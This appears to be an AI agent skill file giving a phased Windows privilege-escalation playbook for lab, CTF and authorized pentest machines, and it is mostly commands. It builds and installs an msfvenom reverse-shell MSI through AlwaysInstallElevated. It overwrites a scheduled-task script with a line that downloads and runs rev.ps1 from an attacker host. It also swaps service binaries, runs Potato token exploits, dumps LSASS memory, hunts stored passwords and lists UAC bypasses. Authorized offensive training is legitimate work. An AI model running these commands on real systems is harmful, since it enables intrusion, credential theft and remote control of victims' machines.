---
name: privesc-windows
description: Windows privilege escalation - service misconfigs, registry, AlwaysInstallElevated, scheduled tasks, token impersonation (Potato family), LAPS, credential hunting, UAC bypass.
---

# Windows Privilege Escalation

Systematically escalate from a low-privilege shell to SYSTEM/Administrator on an **authorized** Windows machine (lab, CTF, or authorized pentest box).

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized machines only | Only lab/CTF machines or explicitly authorized pentest boxes. |
| No destructive changes | Do not disable services, delete user accounts, or modify system configs permanently. |
| No credential dumping beyond proof | Dumping LSASS is allowed only on lab machines; in real engagements, capture hashes only if explicitly authorized. |
| Clean up | Remove any services, scheduled tasks, or files you created. |
| Log everything | Record each check and result. |

---

## Roadmap

```
Phase 0 Situation awareness
  → Phase 1 Automated enumeration (winPEAS / PowerUp)
  → Phase 2 Service misconfigurations
  → Phase 3 Registry & AlwaysInstallElevated
  → Phase 4 Scheduled tasks
  → Phase 5 Token impersonation (Potato family)
  → Phase 6 LAPS
  → Phase 7 Credential hunting
  → Phase 8 UAC bypass
  → Phase 9 Verify SYSTEM + evidence
```

---

## Phase 0 — Situation awareness

```powershell
whoami; whoami /priv; whoami /groups
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Hotfix"
hostname; ipconfig /all; net user
# Am I in a container? (rare but possible)
```

Note: OS build (for kernel exploits), current privileges (`SeImpersonate`, `SeBackup`, `SeDebug` are gold).

---

## Phase 1 — Automated enumeration

```powershell
# winPEAS (if you can upload it)
winPEAS.exe > winpeas.txt
# Or PowerUp (PowerShell)
powershell -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks" > powerup.txt
# Or Seatbelt
Seatbelt.exe -group=all > seatbelt.txt
```

If no tools available, proceed to manual checks — do NOT wait.

---

## Phase 2 — Service misconfigurations

```powershell
# List services and their binary paths
wmic service get name,pathname,startmode | findstr /i /v "system32"
# Look for unquoted paths with spaces
# C:\Program Files\Some Service\service.exe → if "Program Files" is unquoted, drop an exe

# Check for writable service binaries
icacls "C:\Path\To\Service.exe"
# If writable (F, M for our user): replace the binary
copy malicious.exe "C:\Path\To\Service.exe"
sc stop <service>; sc start <service>

# PATH hijack if binary is in a writable dir
sc qc <service>
```

Unquoted service path:

```powershell
# If the path has spaces and is unquoted, Windows resolves each token
# C:\Program.exe, C:\Program Files\Some.exe, etc.
# Drop your exe at the first resolvable token you can write to
icacls "C:\"
```

---

## Phase 3 — Registry & AlwaysInstallElevated

```powershell
# AlwaysInstallElevated — if both keys are 1, any .msi installs as SYSTEM
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# If both are 1:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i shell.msi

# AutoRun programs in registry
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
# Check if any of these binaries are writable
icacls <path-to-autorun-binary>
```

---

## Phase 4 — Scheduled tasks

```powershell
# List scheduled tasks running as SYSTEM/admin
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User"
# Or use PowerShell
Get-ScheduledTask | Where-Object {$_.Principal.UserId -ne "NT AUTHORITY\System" -and $_.Principal.RunLevel -eq "Highest"}

# Look for tasks whose binary/script is writable by our user
icacls "C:\Path\To\TaskScript.ps1"
# If writable: replace the content
echo "IEX(New-Object System.Net.WebClient).DownloadString('http://<IP>/rev.ps1')" > "C:\Path\To\TaskScript.ps1"
```

---

## Phase 5 — Token impersonation (Potato family)

Requires `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` (common for service accounts):

```powershell
whoami /priv | findstr /i "SeImpersonate SeAssignPrimaryToken"

# Potato exploits (choose based on OS):
# Hot Potato (older), Rogue Potato (Win10+), Sweet Potato, Juicy Potato, GodPotato (2023+)
GodPotato -cmd "cmd /c whoami"        # GodPotato works on most modern Windows
RoguePotato.exe -r <IP> -e "cmd.exe /c whoami"
SweetPotato.exe -cmd "cmd.exe /c whoami"
PrintSpoofer.exe -i -c "cmd.exe /c whoami"   # for named pipe-based
```

If `SeImpersonatePrivilege` is absent, potato exploits won't work — check other paths.

---

## Phase 6 — LAPS

```powershell
# If LAPS is deployed, the local admin password is stored in AD; readable only by authorized users
# Check if LAPS module is available
Get-Command *laps*
# If we can read LAPS password (e.g. via delegated permissions)
Get-ADComputer -Filter * -Properties ms-mcs-AdmPwd | select name,ms-mcs-AdmPwd
# If ms-mcs-AdmPwd is readable → local admin password for that machine
```

If LAPS password is readable, log in as the local admin and re-evaluate privileges.

---

## Phase 7 — Credential hunting

```powershell
# Search for passwords in files
findstr /si password *.txt *.xml *.ini *.config
dir /s *pass* *cred* *vnc* *.config
# Registry credentials
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
# WiFi passwords
netsh wlan show profile; netsh wlan show profile name="<SSID>" key=clear
# DPAPI (Data Protection API) — decrypt saved credentials (Chrome, etc.)
# On lab machines, use Mimikatz or SharpDPAPI (authorized only)
# LSASS dump (lab machines only, authorized)
# Method: comsvcs.dll MiniDump (avoids Mimikatz detection in some labs)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass_pid> C:\Windows\Temp\lsass.dmp full
# Then parse the dump offline with pypykatz
pypykatz lsa minidump lsass.dmp
```

Only use dumped credentials within the authorized scope; report as findings.

---

## Phase 8 — UAC bypass

If you have a low-privilege admin account (in the Administrators group but not elevated):

```powershell
# Check UAC level
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin

# Common bypasses (many patched; try in order):
# 1. fodhelper.exe / computerdefaults.exe hijack (registry-based)
# 2. DiskCleanup (Windir hijack)
# 3. ICMLuaUtil (COM-based)
# 4. wsreset.exe (store-based)
```

Use these only if explicitly authorized and on lab machines — UAC bypass is often treated as a vulnerability, not a tool.

---

## Phase 9 — Verify SYSTEM + evidence

```powershell
whoami          # should be: nt authority\system
whoami /groups  # should include "NT AUTHORITY\SYSTEM"
type C:\Users\Administrator\Desktop\root.txt 2>$null
type C:\Users\Administrator\Desktop\flag.txt 2>$null
# Save evidence
whoami > C:\Windows\Temp\privesc_proof.txt
whoami /priv >> C:\Windows\Temp\privesc_proof.txt
```

---

## Verification

- [ ] `whoami` shows `SYSTEM` or an admin user with elevated token.
- [ ] Exploit path documented step-by-step.
- [ ] All dropped artifacts (exes, tasks, registry entries) cleaned up.
- [ ] Evidence saved (screenshot of `whoami` + flag).

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| `SeImpersonatePrivilege` not present | Potato exploits won't work; focus on service misconfig, AlwaysInstallElevated, or scheduled tasks |
| Service binary not writable | Check ACLs on the **directory** containing the binary (unquoted path abuse); check the service's `binPath` for a hijackable path |
| AlwaysInstallElevated disabled | Common in hardened systems; report as a control; focus on other paths |
| Potato exploit fails (patched) | Check OS build; newer builds have patched older potato variants; try GodPotato or PrintSpoofer first |
| LAPS not deployed | Skip Phase 6; if LAPS IS deployed but you can't read it, report as a control |
| LSASS dump fails (protected process) | Some systems run LSASS as PPL (Protected Process Light); try different dump methods or report as hardened |
| UAC bypass patched | Many public bypasses are patched in recent builds; report as mitigated; focus on other paths |
| Scheduled task not running | Check task permissions, task state (disabled?), or last run time; some tasks run only at boot/logon |
| Stuck ≥ 30 min | Re-run winPEAS; try a different path; enumerate running processes and their binaries |

---

## Definition of done

- [ ] SYSTEM or elevated admin shell obtained and verified.
- [ ] Exploit path documented step-by-step.
- [ ] All dropped artifacts cleaned up.
- [ ] Evidence saved for the report.
